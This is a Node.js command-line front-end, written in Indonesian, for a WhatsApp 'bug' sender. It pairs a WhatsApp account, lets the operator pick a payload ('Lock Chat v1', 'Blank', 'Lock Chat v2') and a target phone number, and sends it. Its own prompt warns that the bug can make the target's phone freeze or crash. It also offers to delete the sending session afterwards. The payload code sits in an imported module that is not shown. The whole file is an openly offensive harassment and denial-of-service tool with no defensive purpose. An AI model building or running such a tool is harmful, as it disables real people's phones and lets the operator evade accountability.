// index.js
const chalk = require('chalk');
const { startPairing, getSock, isSanderOn, ask, disconnectSander } = require('./sander');
const { sleep, bugMap } = require('./function');

// ===== Banner =====
function banner() {
  console.clear();
  console.log(chalk.red.bold('=============================='));
  console.log(chalk.red.bold('         F R O M E  Z E R O   '));
  console.log(chalk.red('            version 1.2       '));
  console.log(chalk.red.bold('=============================='));
  console.log('');
}

// ===== Menu Utama =====
async function mainMenu() {
  while (true) {
    banner();
    console.log(chalk.white('(1) Pairing WA'));
    console.log(chalk.white('(2) Menu Bug'));
    console.log(chalk.white('(3) Exit'));
    console.log('');

    const pilih = await ask(chalk.cyan('Pilih > '));

    if (pilih === '1') {
      await menuPairing();
    } else if (pilih === '2') {
      if (!isSanderOn()) {
        console.log(chalk.yellow('\n[!] Sander belum on. Silakan pairing dulu.\n'));
        await ask('Tekan Enter untuk kembali...');
      } else {
        await menuBug();
      }
    } else if (pilih === '3') {
      console.log(chalk.red('Keluar...'));
      process.exit(0);
    } else {
      console.log(chalk.red('Pilihan tidak valid!'));
      await sleep(800);
    }
  }
}

// ===== Menu Pairing =====
async function menuPairing() {
  banner();
  console.log(chalk.white('=== PAIRING WHATSAPP ===\n'));
  const nomor = await ask('Masukkan nomor (contoh 628xxxx): ');

  if (!nomor || !/^\d{8,15}$/.test(nomor)) {
    console.log(chalk.red('\nNomor tidak valid!\n'));
    await ask('Tekan Enter untuk kembali...');
    return;
  }

  try {
    await startPairing(nomor);

    while (true) {
      console.log('');
      console.log(chalk.white('(1) Refresh status sander'));
      const r = await ask(chalk.cyan('Pilih > '));

      if (r === '1') {
        if (isSanderOn()) {
          console.log(chalk.green('\nSander sudah ON ✓'));
        } else {
          console.log(chalk.red('\nSander belum ON ✗'));
        }
        await ask('\nKetik 1 untuk kembali ke menu utama...');
        return;
      } else {
        console.log(chalk.red('Pilihan tidak valid!'));
      }
    }
  } catch (e) {
    console.log(chalk.red('\n[!] Gagal pairing: ' + e.message + '\n'));
    await ask('Tekan Enter untuk kembali...');
  }
}

// ===== Menu Bug =====
async function menuBug() {
  banner();
  console.log(chalk.white('=== MENU BUG ===\n'));
  console.log(chalk.white('(1) Lock Chat v1'));
  console.log(chalk.white('(2) Blank'));
  console.log(chalk.white('(3) Lock Chat v2'));
  console.log('');

  const pilih = await ask(chalk.cyan('Pilih bug > '));
  const bug = bugMap[pilih];

  if (!bug) {
    console.log(chalk.red('Pilihan tidak valid!'));
    await sleep(800);
    return;
  }

  const target = await ask('Masukkan nomor target (contoh 628xxxx): ');
  if (!target || !/^\d{8,15}$/.test(target)) {
    console.log(chalk.red('\nNomor tidak valid!\n'));
    await ask('Tekan Enter untuk kembali...');
    return;
  }

  // ==========================================
  // 🔥 KONFIRMASI PENGIRIMAN
  // ==========================================
  banner();
  console.log(chalk.yellow('=== KONFIRMASI PENGIRIMAN ===\n'));
  console.log(chalk.white('Bug     : ') + chalk.red.bold(bug.name));
  console.log(chalk.white('Target  : ') + chalk.red.bold(target));
  console.log(chalk.white('Sander  : ') + chalk.green('ON'));
  console.log('');
  console.log(chalk.yellow('⚠  Pastikan nomor target BENAR.'));
  console.log(chalk.yellow('⚠  Bug bisa bikin HP target freeze/crash.\n'));

  const konfirmasi = await ask(chalk.cyan('Lanjut kirim? (y/n) > '));
  if (konfirmasi.toLowerCase() !== 'y') {
    console.log(chalk.red('\n[!] Dibatalkan.\n'));
    await sleep(1000);
    return;
  }

  // ==========================================
  // TANYA AUTO-DISCONNECT
  // ==========================================
  console.log('');
  const autoOff = await ask(chalk.cyan('Auto-disconnect setelah kirim? (y/n) > '));
  const doAutoOff = autoOff.toLowerCase() === 'y';

  // ==========================================
  // EKSEKUSI
  // ==========================================
  console.log(chalk.yellow('\nTunggu sebentar...\n'));
  await sleep(1500);

  try {
    const sock = getSock();
    const jid = target.includes('@') ? target : target + '@s.whatsapp.net';
    await bug.fn(sock, jid);
    console.log(chalk.green('\n✓ Bug terkirim ke ' + target));

    if (doAutoOff) {
      console.log(chalk.yellow('\n[!] Memutus koneksi & menghapus session...'));
      await sleep(2000);
      const ok = await disconnectSander();
      if (ok) {
        console.log(chalk.green('[✓] Sander OFFLINE. Session dihapus.'));
        console.log(chalk.cyan('\nKamu harus pairing ulang untuk kirim bug lagi.'));
      } else {
        console.log(chalk.red('[!] Gagal disconnect, cek manual.'));
      }
    }
  } catch (e) {
    console.log(chalk.red('\n✗ Gagal mengirim bug: ' + e.message));
  }

  await ask('\nKetik 1 untuk kembali...');
}

// ===== Start =====
mainMenu().catch((e) => {
  console.error(chalk.red('Fatal error: ' + e.message));
  process.exit(1);
});